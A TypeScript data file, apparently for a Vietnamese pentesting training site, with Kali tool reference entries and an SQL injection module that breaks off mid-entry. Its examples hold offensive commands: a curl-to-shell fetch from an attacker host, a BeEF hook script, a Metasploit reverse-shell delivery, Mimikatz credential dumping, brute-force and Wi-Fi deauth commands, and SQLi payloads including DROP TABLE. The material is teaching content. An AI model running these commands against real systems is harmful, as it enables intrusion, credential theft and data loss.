export interface VulnExample {
  title: string;
  vulnerableCode: string;
  secureCode: string;
  explanation: string;
  exploitExample: string;
}

export interface KaliTool {
  name: string;
  category: string;
  description: string;
  usage: string;
  flags: { flag: string; desc: string }[];
  example: string;
}

export interface LabChallenge {
  id: string;
  title: string;
  difficulty: 'Beginner' | 'Intermediate' | 'Advanced' | 'Expert';
  category: string;
  description: string;
  objective: string;
  hints: string[];
  solution: string;
  tools: string[];
  steps: string[];
}

export interface VulnModule {
  id: string;
  title: string;
  icon: string;
  category: string;
  severity: 'Critical' | 'High' | 'Medium' | 'Low' | 'Info';
  owaspRef: string;
  description: string;
  howItWorks: string;
  impact: string[];
  prevention: string[];
  examples: VulnExample[];
  relatedTools: string[];
  labs: LabChallenge[];
  references: { title: string; url: string }[];
}

export const kaliTools: KaliTool[] = [
  // === INFORMATION GATHERING ===
  {
    name: 'Nmap',
    category: 'Information Gathering',
    description: 'Network exploration tool và security/port scanner. Là công cụ quan trọng nhất để khám phá mạng và kiểm tra bảo mật.',
    usage: 'nmap [Scan Type] [Options] {target}',
    flags: [
      { flag: '-sS', desc: 'TCP SYN scan (stealth scan)' },
      { flag: '-sV', desc: 'Phát hiện phiên bản dịch vụ' },
      { flag: '-O', desc: 'Phát hiện hệ điều hành' },
      { flag: '-A', desc: 'Aggressive scan (OS, version, script, traceroute)' },
      { flag: '-p-', desc: 'Quét tất cả 65535 ports' },
      { flag: '-sC', desc: 'Chạy default NSE scripts' },
      { flag: '--script=vuln', desc: 'Chạy vulnerability scanning scripts' },
      { flag: '-T4', desc: 'Tốc độ quét nhanh (0-5)' },
      { flag: '-oN/-oX/-oG', desc: 'Output: Normal/XML/Grepable' },
      { flag: '--top-ports 1000', desc: 'Quét 1000 ports phổ biến nhất' },
    ],
    example: `# Quét nhanh top 1000 ports
nmap -sV -sC -T4 target.com

# Quét toàn bộ ports với version detection
nmap -sS -sV -p- -T4 target.com

# Vulnerability scanning
nmap --script=vuln target.com

# Quét một subnet
nmap -sn 192.168.1.0/24`,
  },
  {
    name: 'Gobuster',
    category: 'Information Gathering',
    description: 'Tool brute-force để tìm URIs (directories, files), DNS subdomains, Virtual Host names, và Amazon S3 buckets.',
    usage: 'gobuster [mode] -u [url] -w [wordlist]',
    flags: [
      { flag: 'dir', desc: 'Directory/file brute-force mode' },
      { flag: 'dns', desc: 'DNS subdomain brute-force mode' },
      { flag: 'vhost', desc: 'Virtual host brute-force mode' },
      { flag: '-u', desc: 'Target URL' },
      { flag: '-w', desc: 'Path to wordlist' },
      { flag: '-x', desc: 'File extension(s) to search for' },
      { flag: '-t', desc: 'Number of concurrent threads' },
      { flag: '-s', desc: 'Positive status codes' },
      { flag: '-k', desc: 'Skip TLS certificate verification' },
    ],
    example: `# Directory brute-force
gobuster dir -u http://target.com -w /usr/share/wordlists/dirb/common.txt

# Với file extensions
gobuster dir -u http://target.com -w /usr/share/wordlists/dirb/common.txt -x php,html,txt

# DNS subdomain enumeration
gobuster dns -d target.com -w /usr/share/wordlists/subdomains.txt`,
  },
  {
    name: 'Nikto',
    category: 'Information Gathering',
    description: 'Web server scanner kiểm tra hơn 6700 file/CGI nguy hiểm, phiên bản server lỗi thời, và các vấn đề cấu hình.',
    usage: 'nikto -h [target]',
    flags: [
      { flag: '-h', desc: 'Target host' },
      { flag: '-p', desc: 'Port to scan' },
      { flag: '-ssl', desc: 'Force SSL mode' },
      { flag: '-Tuning', desc: 'Scan tuning (1-9)' },
      { flag: '-output', desc: 'Output file' },
      { flag: '-Format', desc: 'Output format (csv, htm, xml)' },
    ],
    example: `# Basic scan
nikto -h http://target.com

# Scan specific port with SSL
nikto -h target.com -p 443 -ssl

# Full tuning scan
nikto -h http://target.com -Tuning 123456789`,
  },
  {
    name: 'WhatWeb',
    category: 'Information Gathering',
    description: 'Nhận diện website: CMS, framework, JavaScript libraries, web servers, embedded devices, version numbers, email, IDs, etc.',
    usage: 'whatweb [options] [URLs]',
    flags: [
      { flag: '-v', desc: 'Verbose output' },
      { flag: '-a', desc: 'Aggression level (1-4)' },
      { flag: '--color=never', desc: 'Disable color output' },
      { flag: '--log-json', desc: 'Log output in JSON' },
    ],
    example: `# Basic fingerprint
whatweb target.com

# Aggressive scan
whatweb -a 4 -v target.com`,
  },
  {
    name: 'theHarvester',
    category: 'Information Gathering',
    description: 'Thu thập emails, subdomains, hosts, employee names, open ports, banners từ các nguồn public.',
    usage: 'theHarvester -d [domain] -b [source]',
    flags: [
      { flag: '-d', desc: 'Domain to search' },
      { flag: '-b', desc: 'Data source (google, bing, linkedin, etc.)' },
      { flag: '-l', desc: 'Limit results' },
      { flag: '-f', desc: 'Output file (HTML, XML)' },
    ],
    example: `# Search all sources
theHarvester -d target.com -b all

# Search specific source
theHarvester -d target.com -b google -l 500`,
  },
  {
    name: 'Recon-ng',
    category: 'Information Gathering',
    description: 'Framework trinh sát web toàn diện (Web Reconnaissance framework) viết bằng Python. Có cấu trúc tương tự Metasploit, thu thập dữ liệu từ các nguồn mở (OSINT).',
    usage: 'recon-ng',
    flags: [
      { flag: 'modules search', desc: 'Tìm kiếm module' },
      { flag: 'modules load', desc: 'Tải module' },
      { flag: 'options set', desc: 'Thiết lập tham số cho module' },
      { flag: 'run', desc: 'Chạy module' },
    ],
    example: `# Khởi động Recon-ng
recon-ng

# Tìm kiếm các module liên quan đến domain
[recon-ng][default] > modules search domain

# Sử dụng module hackertarget
[recon-ng][default] > modules load recon/domains-hosts/hackertarget
[recon-ng][default][hackertarget] > options set SOURCE target.com
[recon-ng][default][hackertarget] > run`,
  },
  {
    name: 'Amass',
    category: 'Information Gathering',
    description: 'Công cụ ánh xạ mạng (Network mapping) và thu thập tài sản đối ngoại (external asset discovery) chuyên sâu sử dụng OSINT.',
    usage: 'amass enum [options] -d [domain]',
    flags: [
      { flag: 'enum', desc: 'Thực hiện quá trình thu thập thông tin' },
      { flag: '-d', desc: 'Domain mục tiêu' },
      { flag: '-active', desc: 'Kích hoạt phương pháp active methods' },
      { flag: '-src', desc: 'Hiển thị nguồn dữ liệu' },
      { flag: '-ip', desc: 'Hiển thị địa chỉ IP' },
    ],
    example: `# Thu thập subdomain cơ bản
amass enum -d target.com

# Thu thập chi tiết với các phương pháp active
amass enum -active -d target.com -src -ip`,
  },
  // === VULNERABILITY ANALYSIS ===
  {
    name: 'SQLMap',
    category: 'Vulnerability Analysis',
    description: 'Tool tự động phát hiện và khai thác SQL injection. Hỗ trợ nhiều loại database: MySQL, Oracle, PostgreSQL, MS SQL, SQLite, etc.',
    usage: 'sqlmap -u [url] [options]',
    flags: [
      { flag: '-u', desc: 'Target URL với parameter' },
      { flag: '--dbs', desc: 'Liệt kê databases' },
      { flag: '-D', desc: 'Chỉ định database' },
      { flag: '--tables', desc: 'Liệt kê tables' },
      { flag: '-T', desc: 'Chỉ định table' },
      { flag: '--dump', desc: 'Dump dữ liệu table' },
      { flag: '--forms', desc: 'Tự động phân tích forms' },
      { flag: '--batch', desc: 'Tự động trả lời (default)' },
      { flag: '--level', desc: 'Level kiểm tra (1-5)' },
      { flag: '--risk', desc: 'Risk level (1-3)' },
      { flag: '--os-shell', desc: 'Lấy OS shell' },
      { flag: '-r', desc: 'Load HTTP request từ file' },
      { flag: '--tamper', desc: 'Sử dụng tamper scripts' },
      { flag: '--technique', desc: 'Chỉ định technique (BEUSTQ)' },
    ],
    example: `# Basic SQL injection test
sqlmap -u "http://target.com/page?id=1" --dbs

# Dump specific table
sqlmap -u "http://target.com/page?id=1" -D dbname -T users --dump

# POST request injection
sqlmap -u "http://target.com/login" --data="user=admin&pass=test" --batch

# With tamper script for WAF bypass
sqlmap -u "http://target.com/page?id=1" --tamper=space2comment --level=5 --risk=3`,
  },
  {
    name: 'WPScan',
    category: 'Vulnerability Analysis',
    description: 'WordPress vulnerability scanner. Kiểm tra WordPress core, plugins, themes cho các lỗ hổng đã biết.',
    usage: 'wpscan --url [target] [options]',
    flags: [
      { flag: '--url', desc: 'Target WordPress URL' },
      { flag: '-e', desc: 'Enumerate (vp,vt,u,ap,at)' },
      { flag: '--api-token', desc: 'WPVulnDB API token' },
      { flag: '--passwords', desc: 'Password list for brute-force' },
      { flag: '--usernames', desc: 'Username list' },
      { flag: '--plugins-detection', desc: 'Detection mode (mixed, passive, aggressive)' },
    ],
    example: `# Full enumeration
wpscan --url http://target.com -e vp,vt,u

# Brute-force login
wpscan --url http://target.com --passwords rockyou.txt --usernames admin`,
  },
  {
    name: 'OpenVAS',
    category: 'Vulnerability Analysis',
    description: 'Trình quét lỗ hổng mạng toàn diện (Network vulnerability scanner). Là phiên bản mã nguồn mở, cung cấp Greenbone Security Assistant (GUI).',
    usage: 'Truy cập qua Web GUI (thường là https://localhost:9392)',
    flags: [
      { flag: 'Full and fast', desc: 'Profile quét tiêu chuẩn và nhanh gọn' },
      { flag: 'Full and very deep', desc: 'Profile quét chi tiết nhưng chậm' },
      { flag: 'Discovery', desc: 'Chỉ khám phá các thiết bị mạng' },
    ],
    example: `# Khởi động dịch vụ OpenVAS
gvm-start

# Đăng nhập vào trình duyệt
Truy cập: https://localhost:9392
1. Tạo Target (Mục tiêu)
2. Tạo Task (Nhiệm vụ) liên kết với Target
3. Nhấn Play để bắt đầu quét`,
  },
  {
    name: 'Nessus',
    category: 'Vulnerability Analysis',
    description: 'Một trong những công cụ quét lỗ hổng phổ biến nhất (phiên bản thương mại/Essentials). Phát hiện lỗ hổng, cấu hình sai và malware.',
    usage: 'Truy cập qua Web GUI (thường là https://localhost:8834)',
    flags: [
      { flag: 'Basic Network Scan', desc: 'Quét mạng toàn diện cơ bản' },
      { flag: 'Advanced Scan', desc: 'Tùy chỉnh mục tiêu quét sâu' },
      { flag: 'Web Application Tests', desc: 'Kiểm tra lỗi ứng dụng web' },
    ],
    example: `# Khởi động dịch vụ Nessus
systemctl start nessusd

# Đăng nhập vào trình duyệt
Truy cập: https://localhost:8834
1. Chọn New Scan -> Basic Network Scan
2. Nhập IP mục tiêu
3. Lưu và Lauch (Khởi chạy)`,
  },
  // === WEB APPLICATION ANALYSIS ===
  {
    name: 'Burp Suite',
    category: 'Web Application Analysis',
    description: 'Nền tảng tích hợp để kiểm thử bảo mật ứng dụng web. Bao gồm proxy, scanner, intruder, repeater, và nhiều công cụ khác.',
    usage: 'GUI Application - Proxy trên 127.0.0.1:8080',
    flags: [
      { flag: 'Proxy', desc: 'Intercept và modify HTTP/HTTPS traffic' },
      { flag: 'Scanner', desc: 'Tự động scan lỗ hổng (Pro)' },
      { flag: 'Intruder', desc: 'Automated customized attacks' },
      { flag: 'Repeater', desc: 'Manually modify và re-send requests' },
      { flag: 'Decoder', desc: 'Encode/decode data' },
      { flag: 'Comparer', desc: 'So sánh data' },
      { flag: 'Sequencer', desc: 'Phân tích session tokens' },
    ],
    example: `# Cấu hình Proxy:
1. Mở Burp Suite → Proxy → Options
2. Listener: 127.0.0.1:8080
3. Cấu hình browser proxy → 127.0.0.1:8080
4. Import Burp CA certificate

# Intercept request:
Proxy → Intercept → Intercept is on
→ Modify request → Forward

# Send to Repeater:
Right-click request → Send to Repeater
→ Modify parameters → Send`,
  },
  {
    name: 'OWASP ZAP',
    category: 'Web Application Analysis',
    description: 'Zed Attack Proxy - Tool miễn phí, open-source để tìm lỗ hổng trong web applications. Tương tự Burp Suite nhưng free.',
    usage: 'zaproxy (GUI) hoặc zap-cli (CLI)',
    flags: [
      { flag: 'Automated Scan', desc: 'Quick automated scan' },
      { flag: 'Manual Explore', desc: 'Proxy-based manual testing' },
      { flag: 'Active Scan', desc: 'Actively attack target' },
      { flag: 'Fuzzer', desc: 'Fuzz parameters' },
      { flag: 'Ajax Spider', desc: 'Crawl Ajax applications' },
    ],
    example: `# CLI quick scan
zap-cli quick-scan http://target.com

# Full scan
zap-cli active-scan http://target.com

# API scan
zap-cli -p 8090 open-url http://target.com`,
  },
  // === EXPLOITATION ===
  {
    name: 'Metasploit Framework',
    category: 'Exploitation',
    description: 'Framework kiểm thử thâm nhập mạnh nhất. Chứa hàng nghìn exploits, payloads, và auxiliary modules.',
    usage: 'msfconsole',
    flags: [
      { flag: 'search', desc: 'Tìm modules' },
      { flag: 'use', desc: 'Chọn module' },
      { flag: 'set', desc: 'Đặt option' },
      { flag: 'exploit/run', desc: 'Chạy module' },
      { flag: 'sessions', desc: 'Quản lý sessions' },
      { flag: 'info', desc: 'Xem thông tin module' },
      { flag: 'show options', desc: 'Xem options cần thiết' },
    ],
    example: `# Khởi động
msfconsole

# Tìm exploit
msf> search type:exploit platform:linux apache

# Sử dụng exploit
msf> use exploit/multi/http/apache_mod_cgi_bash_env_exec
msf> set RHOSTS target.com
msf> set TARGETURI /cgi-bin/vulnerable.cgi
msf> exploit

# Web delivery
msf> use exploit/multi/script/web_delivery
msf> set target 1
msf> set payload python/meterpreter/reverse_tcp
msf> set LHOST attacker_ip
msf> exploit`,
  },
  {
    name: 'BeEF',
    category: 'Exploitation',
    description: 'Browser Exploitation Framework - Tập trung vào khai thác lỗ hổng web browser. Rất hữu ích khi kết hợp với XSS.',
    usage: 'beef-xss',
    flags: [
      { flag: 'Hook URL', desc: 'http://attacker:3000/hook.js' },
      { flag: 'Panel', desc: 'http://attacker:3000/ui/panel' },
      { flag: 'Commands', desc: 'Browser commands & modules' },
    ],
    example: `# Khởi động BeEF
beef-xss

# Hook script để inject vào XSS
<script src="http://attacker:3000/hook.js"></script>

# Sau khi hook được browser:
1. Mở panel: http://127.0.0.1:3000/ui/panel
2. Chọn hooked browser
3. Commands → Social Engineering → Fake Login
4. Commands → Network → Port Scanner`,
  },
  {
    name: 'Armitage',
    category: 'Exploitation',
    description: 'Giao diện đồ họa (GUI) cho Metasploit Framework. Hỗ trợ làm việc nhóm, quản lý mục tiêu trực quan và sử dụng các tính năng tự động hóa khai thác (Hail Mary).',
    usage: 'armitage',
    flags: [
      { flag: 'Nmap Scan', desc: 'Quét tự động qua MSF' },
      { flag: 'Find Attacks', desc: 'Đề xuất các module khai thác phù hợp' },
      { flag: 'Hail Mary', desc: 'Auto-exploit (ném hết các exploit vào mục tiêu)' },
    ],
    example: `# Khởi động PostgreSQL trước
systemctl start postgresql

# Khởi chạy Armitage
armitage

# Trên giao diện:
1. Hosts -> Nmap Scan -> Intense Scan
2. Attacks -> Find Attacks
3. Chuột phải vào mục tiêu -> Attack -> Chọn exploit`,
  },
  // === PASSWORD ATTACKS ===
  {
    name: 'Hydra',
    category: 'Password Attacks',
    description: 'Brute-force login cracker nhanh và flexible. Hỗ trợ nhiều protocols: HTTP, FTP, SSH, MySQL, SMB, etc.',
    usage: 'hydra [options] [target] [service]',
    flags: [
      { flag: '-l/-L', desc: 'Login name / Login name list' },
      { flag: '-p/-P', desc: 'Password / Password list' },
      { flag: '-s', desc: 'Port number' },
      { flag: '-f', desc: 'Stop khi tìm được valid pair' },
      { flag: '-t', desc: 'Số threads (default 16)' },
      { flag: '-V', desc: 'Verbose mode' },
      { flag: '-o', desc: 'Output file' },
    ],
    example: `# HTTP POST form brute-force
hydra -l admin -P /usr/share/wordlists/rockyou.txt \\
  target.com http-post-form \\
  "/login:user=^USER^&pass=^PASS^:Invalid credentials" -V

# SSH brute-force
hydra -L users.txt -P passwords.txt target.com ssh -t 4

# FTP brute-force
hydra -l admin -P rockyou.txt ftp://target.com`,
  },
  {
    name: 'John the Ripper',
    category: 'Password Attacks',
    description: 'Password cracker mạnh mẽ, hỗ trợ nhiều hash formats. Có thể crack passwords từ hash files.',
    usage: 'john [options] [password-files]',
    flags: [
      { flag: '--wordlist', desc: 'Wordlist mode' },
      { flag: '--rules', desc: 'Enable word mangling rules' },
      { flag: '--format', desc: 'Chỉ định hash format' },
      { flag: '--show', desc: 'Show cracked passwords' },
      { flag: '--incremental', desc: 'Incremental (brute-force) mode' },
    ],
    example: `# Crack password hashes
john --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt

# Specify format
john --format=raw-md5 --wordlist=rockyou.txt hashes.txt

# Show cracked passwords
john --show hashes.txt

# Crack /etc/shadow
unshadow /etc/passwd /etc/shadow > combined.txt
john --wordlist=rockyou.txt combined.txt`,
  },
  {
    name: 'Hashcat',
    category: 'Password Attacks',
    description: 'GPU-based password cracker cực nhanh. Hỗ trợ hơn 300 hash types và nhiều attack modes.',
    usage: 'hashcat -m [hash-type] -a [attack-mode] [hash] [wordlist]',
    flags: [
      { flag: '-m', desc: 'Hash type (0=MD5, 1000=NTLM, 1800=sha512crypt)' },
      { flag: '-a', desc: 'Attack mode (0=dict, 1=combo, 3=brute, 6=hybrid)' },
      { flag: '-r', desc: 'Rules file' },
      { flag: '-o', desc: 'Output file' },
      { flag: '--force', desc: 'Ignore warnings' },
      { flag: '-w', desc: 'Workload profile (1-4)' },
    ],
    example: `# Dictionary attack on MD5
hashcat -m 0 -a 0 hash.txt /usr/share/wordlists/rockyou.txt

# Brute-force attack
hashcat -m 0 -a 3 hash.txt ?a?a?a?a?a?a

# Rule-based attack
hashcat -m 0 -a 0 hash.txt rockyou.txt -r rules/best64.rule`,
  },
  {
    name: 'Crunch',
    category: 'Password Attacks',
    description: 'Trình tạo wordlist (từ điển) dựa trên các tiêu chí (độ dài, ký tự cụ thể, mẫu). Rất hữu ích khi kết hợp với Hydra, Hashcat hoặc John.',
    usage: 'crunch <min-len> <max-len> [charset] [options]',
    flags: [
      { flag: '-t', desc: 'Chỉ định pattern (@ cho chữ thường, , cho viết hoa, % số, ^ ký tự đặc biệt)' },
      { flag: '-o', desc: 'Ghi ra file' },
      { flag: '-z', desc: 'Nén file output (gzip, bzip2)' },
    ],
    example: `# Tạo từ điển từ 4 đến 8 ký tự, chỉ dùng số
crunch 4 8 0123456789 -o numbers.txt

# Tạo từ điển với pattern "admin202X" (X là số)
crunch 9 9 -t admin202% -o years.txt`,
  },
  // === SNIFFING & SPOOFING ===
  {
    name: 'Wireshark',
    category: 'Sniffing & Spoofing',
    description: 'Network protocol analyzer số 1. Capture và phân tích network traffic real-time.',
    usage: 'wireshark (GUI) hoặc tshark (CLI)',
    flags: [
      { flag: '-i', desc: 'Interface to capture' },
      { flag: '-f', desc: 'Capture filter (BPF syntax)' },
      { flag: '-Y', desc: 'Display filter' },
      { flag: '-w', desc: 'Write to file' },
      { flag: '-r', desc: 'Read from file' },
    ],
    example: `# Capture HTTP traffic
tshark -i eth0 -f "port 80" -w capture.pcap

# Display filter examples
http.request.method == "POST"
tcp.port == 443
ip.addr == 192.168.1.1
http contains "password"

# Extract credentials
tshark -r capture.pcap -Y "http.request.method==POST" -T fields -e http.file_data`,
  },
  {
    name: 'Responder',
    category: 'Sniffing & Spoofing',
    description: 'LLMNR/NBT-NS/mDNS Poisoner. Thu thập NTLMv1/v2 hashes trên mạng nội bộ.',
    usage: 'responder -I [interface]',
    flags: [
      { flag: '-I', desc: 'Interface to listen on' },
      { flag: '-w', desc: 'Start WPAD rogue proxy' },
      { flag: '-r', desc: 'Enable answers for WREDIR' },
      { flag: '-d', desc: 'Enable DHCP answers' },
      { flag: '-F', desc: 'Force NTLM/Basic auth on WPAD' },
    ],
    example: `# Start Responder
responder -I eth0 -wrf

# Captured hashes saved to:
# /usr/share/responder/logs/

# Crack with hashcat
hashcat -m 5600 hash.txt wordlist.txt`,
  },
  // === POST EXPLOITATION ===
  {
    name: 'LinPEAS',
    category: 'Post Exploitation',
    description: 'Linux Privilege Escalation Awesome Scripts. Tự động tìm paths để leo thang đặc quyền trên Linux.',
    usage: 'chmod +x linpeas.sh && ./linpeas.sh',
    flags: [
      { flag: '-a', desc: 'All checks (slower)' },
      { flag: '-s', desc: 'Superfast (less checks)' },
      { flag: '-P', desc: 'Password to use for sudo' },
    ],
    example: `# Transfer và chạy
# Trên attacker:
python3 -m http.server 8000

# Trên target:
curl http://attacker:8000/linpeas.sh | sh

# Hoặc download rồi chạy
wget http://attacker:8000/linpeas.sh
chmod +x linpeas.sh
./linpeas.sh -a | tee linpeas_output.txt`,
  },
  {
    name: 'Chisel',
    category: 'Post Exploitation',
    description: 'HTTP tunnel nhanh, dùng để tạo port forwarding/tunneling qua firewalls.',
    usage: 'chisel [server|client] [options]',
    flags: [
      { flag: 'server', desc: 'Run as server' },
      { flag: 'client', desc: 'Run as client' },
      { flag: '-p', desc: 'Port to listen on' },
      { flag: '--reverse', desc: 'Allow reverse port forwarding' },
      { flag: '-v', desc: 'Verbose mode' },
    ],
    example: `# Trên attacker (server):
chisel server -p 8000 --reverse

# Trên target (client) - reverse port forward:
chisel client attacker_ip:8000 R:9999:127.0.0.1:80

# SOCKS proxy:
# Server: chisel server -p 8000 --reverse
# Client: chisel client attacker_ip:8000 R:socks`,
  },
  {
    name: 'Mimikatz',
    category: 'Post Exploitation',
    description: 'Công cụ hàng đầu để trích xuất plaintext passwords, hashes, PIN code và kerberos tickets từ bộ nhớ hệ thống Windows (LSASS).',
    usage: 'Chạy trực tiếp trên Windows hoặc qua Meterpreter',
    flags: [
      { flag: 'privilege::debug', desc: 'Xin quyền debug system' },
      { flag: 'sekurlsa::logonpasswords', desc: 'Trích xuất password và hash từ bộ nhớ' },
      { flag: 'lsadump::sam', desc: 'Dump NTLM hash từ file SAM' },
      { flag: 'sekurlsa::pth', desc: 'Pass the Hash attack' },
    ],
    example: `# Từ phiên Meterpreter (khi đã lấy được shell Windows)
meterpreter > load kiwi
meterpreter > creds_all

# Hoặc chạy lệnh mimikatz trực tiếp
meterpreter > execute -f mimikatz.exe -i
mimikatz # privilege::debug
mimikatz # sekurlsa::logonpasswords`,
  },
  // === WIRELESS ATTACKS ===
  {
    name: 'Aircrack-ng',
    category: 'Wireless Attacks',
    description: 'Suite công cụ kiểm tra bảo mật WiFi: monitor mode, packet capture, WEP/WPA cracking.',
    usage: 'aircrack-ng [options] <capture file>',
    flags: [
      { flag: 'airmon-ng', desc: 'Bật/tắt monitor mode' },
      { flag: 'airodump-ng', desc: 'Capture packets' },
      { flag: 'aireplay-ng', desc: 'Inject packets/deauth' },
      { flag: 'aircrack-ng', desc: 'Crack WEP/WPA keys' },
    ],
    example: `# 1. Enable monitor mode
airmon-ng start wlan0

# 2. Scan networks
airodump-ng wlan0mon

# 3. Capture specific AP
airodump-ng -c 6 --bssid AA:BB:CC:DD:EE:FF -w capture wlan0mon

# 4. Deauth attack (force handshake)
aireplay-ng -0 5 -a AA:BB:CC:DD:EE:FF wlan0mon

# 5. Crack WPA handshake
aircrack-ng -w /usr/share/wordlists/rockyou.txt capture-01.cap`,
  },
  {
    name: 'Wifite',
    category: 'Wireless Attacks',
    description: 'Công cụ tự động hóa việc tấn công mạng không dây (WiFi). Tự động chạy tất cả các cuộc tấn công (WEP, WPA, WPS) có thể.',
    usage: 'wifite [options]',
    flags: [
      { flag: '--kill', desc: 'Tự động kill các process gây rối' },
      { flag: '-i', desc: 'Chỉ định interface' },
      { flag: '--wpa', desc: 'Chỉ tấn công WPA networks' },
      { flag: '--wps', desc: 'Chỉ tấn công WPS (Pixie Dust)' },
    ],
    example: `# Chạy Wifite cơ bản (tự động mọi thứ)
wifite --kill

# Chỉ nhắm vào mạng WPA
wifite --wpa --kill`,
  },
  // === REVERSE ENGINEERING & FORENSICS ===
  {
    name: 'Ghidra',
    category: 'Reverse Engineering & Forensics',
    description: 'Framework dịch ngược mã nguồn (SRE) mạnh mẽ, mã nguồn mở, do NSA phát triển. Phân tích mã nguồn nhị phân (binaries).',
    usage: 'ghidra',
    flags: [
      { flag: 'GUI', desc: 'Chạy giao diện đồ họa chính' },
    ],
    example: `# Khởi động Ghidra
ghidra

# Dịch ngược file:
1. Tạo Project mới (File -> New Project)
2. Import file nhị phân (File -> Import File)
3. Nhấp đúp vào file để mở CodeBrowser
4. Chạy Analysis tự động
5. Xem Decompiled C code ở cửa sổ bên phải`,
  },
  {
    name: 'Autopsy',
    category: 'Reverse Engineering & Forensics',
    description: 'Nền tảng điều tra số (Digital Forensics) dựa trên GUI. Phân tích disk images, khôi phục file đã xóa, trích xuất lịch sử duyệt web...',
    usage: 'autopsy',
    flags: [
      { flag: 'Core', desc: 'Sử dụng localhost web server' },
    ],
    example: `# Khởi động Autopsy server
autopsy

# Dịch vụ sẽ chạy ở: http://localhost:9999/autopsy
1. Mở link trên trình duyệt
2. Tạo New Case
3. Add Host -> Add Image (đường dẫn tới file .dd hoặc .img)
4. Analyze data (khôi phục file, tìm kiếm keyword...)`,
  },
  {
    name: 'Binwalk',
    category: 'Reverse Engineering & Forensics',
    description: 'Công cụ nhanh gọn dùng để phân tích, dịch ngược, và giải nén firmware images.',
    usage: 'binwalk [options] <file>',
    flags: [
      { flag: '-e', desc: 'Tự động giải nén (Extract) các file tìm thấy' },
      { flag: '-M', desc: 'Đệ quy quét file đã giải nén' },
      { flag: '-E', desc: 'Tính Entropy (Tìm vùng bị mã hóa/nén cực mạnh)' },
    ],
    example: `# Phân tích file firmware cơ bản
binwalk firmware.bin

# Tự động giải nén toàn bộ thành phần
binwalk -e firmware.bin

# Quét và hiển thị đồ thị entropy
binwalk -E firmware.bin`,
  },
];

export const vulnModules: VulnModule[] = [
  // === 1. SQL INJECTION ===
  {
    id: 'sqli',
    title: 'SQL Injection (SQLi)',
    icon: 'Database',
    category: 'Injection',
    severity: 'Critical',
    owaspRef: 'A03:2021 - Injection',
    description: 'SQL Injection xảy ra khi dữ liệu không đáng tin cậy được gửi đến trình thông dịch SQL như một phần của command hoặc query. Dữ liệu độc hại của attacker có thể lừa trình thông dịch thực thi các lệnh ngoài ý muốn hoặc truy cập dữ liệu trái phép.',
    howItWorks: `Khi ứng dụng web xây dựng SQL query bằng cách nối chuỗi trực tiếp với input từ người dùng, attacker có thể chèn thêm SQL code vào query gốc.

Ví dụ query gốc:
SELECT * FROM users WHERE username = '[USER_INPUT]'

Nếu attacker nhập: ' OR '1'='1
Query trở thành:
SELECT * FROM users WHERE username = '' OR '1'='1'

Điều kiện '1'='1' luôn đúng → trả về TẤT CẢ users.`,
    impact: [
      'Bypass authentication (đăng nhập không cần mật khẩu)',
      'Đọc toàn bộ dữ liệu trong database',
      'Sửa đổi hoặc xóa dữ liệu',
      'Thực thi lệnh hệ thống (trong một số trường hợp)',
      'Chiếm quyền kiểm soát database server',
    ],
    prevention: [
      'Sử dụng Parameterized Queries (Prepared Statements)',
      'Sử dụng ORM (Object-Relational Mapping)',
      'Input validation và sanitization',
      'Principle of Least Privilege cho database accounts',
      'Web Application Firewall (WAF)',
    ],
    examples: [
      {
        title: 'Search Form - User Lookup',
        vulnerableCode: `@app.route('/search')
def search():
    username = request.args.get('username', '')
    # ❌ VULNERABLE: String concatenation
    query = f"SELECT * FROM users WHERE username = '{username}'"
    cursor.execute(query)
    results = cursor.fetchall()
    return render_template('results.html', users=results)`,
        secureCode: `@app.route('/search')
def search():
    username = request.args.get('username', '')
    # ✅ SECURE: Parameterized query
    query = "SELECT * FROM users WHERE username = ?"
    cursor.execute(query, (username,))
    results = cursor.fetchall()
    return render_template('results.html', users=results)`,
        explanation: 'Parameterized query tách biệt SQL code và data. Database engine xử lý parameter như data thuần túy, không phải code SQL.',
        exploitExample: `# Input đơn giản - bypass authentication
' OR '1'='1' --
' OR '1'='1' /*

# UNION-based injection - đọc data từ bảng khác
' UNION SELECT 1,username,password FROM admin_users --

# Error-based injection - trích xuất thông tin
' AND 1=CONVERT(int,(SELECT TOP 1 table_name FROM information_schema.tables)) --

# Time-based blind injection
' OR IF(1=1, SLEEP(5), 0) --

# Stacked queries
'; DROP TABLE users; --`,
      },
      {
        title: 'Login Form Authentication Bypass',
        vulnerableCode: `@app.route('/login', methods=['POST'])
def login():
    user = request.form['username']
    pwd = request.form['password']
    # ❌ VULNERABLE
    query = f"SELECT * FROM users WHERE username='{user}' AND password='{pwd}'"
    result = db.execute(query).fetchone()
    if result:
        session['user'] = result['username']
        return redirect('/dashboard')
    return 'Invalid credentials'`,
        secureCode: `@app.route('/login', methods=['POST'])
def login():
    user = request.form['username']
    pwd = request.form['password']
    # ✅ SECURE: Parameterized + hashed password
    query = "SELECT * FROM users WHERE username = ?"
    result = db.execute(query, (user,)).fetchone()
    if result and check_password_hash(result['password'], pwd):
        session['user'] = result['username']
        return redirect('/dashboard')
    return 'Invalid credentials'`,
        explanation: 'Ngoài parameterized query, passwords cần được hash (bcrypt/argon2) thay vì lưu plaintext.',
        exploitExample: `# Bypass login
Username: admin' --
Password: anything

# Hoặc
Username: ' OR 1=1 --
Password: anything

# Login as specific user
Username: admin'/*
Password: */OR '1'='1`,
      },
    ],
    relatedTools: ['SQLMap', 'Burp Suite', 'OWASP ZAP', 'Havij'],
    labs: [
      {
        id: 'sqli-lab-1',
        title: 'SQLi Lab 1: Basic SQL Injection',
        difficulty: 'Beginner',
        category: 'SQL Injection',
        description: 'Khai thác form tìm kiếm user đơn giản để trích xuất tất cả users từ database.',
        objective: 'Tìm cách hiển thị tất cả users thay vì chỉ user bạn tìm kiếm.',
        hints: [
          'Thử nhập một dấu nháy đơn (\') vào ô tìm kiếm',
          'Quan sát error message - nó tiết lộ SQL query structure',
          'Sử dụng OR với một điều kiện luôn đúng',
        ],
        solution: `Nhập vào search box: ' OR '1'='1

Query trở thành:
SELECT * FROM users WHERE username = '' OR '1'='1'

Kết quả: Tất cả users được hiển thị.`,
        tools: ['Browser', 'Burp Suite'],
        steps: [
          'Mở form tìm kiếm user',
          'Thử tìm kiếm bình thường để hiểu flow',
          'Nhập dấu \' để test SQL injection',
          'Phân tích error message',
          'Craft payload: \' OR \'1\'=\'1',
          'Quan sát kết quả - tất cả records được trả về',
        ],
      },
      {
        id: 'sqli-lab-2',
        title: 'SQLi Lab 2: UNION-Based SQLi',
        difficulty: 'Intermediate',
        category: 'SQL Injection',
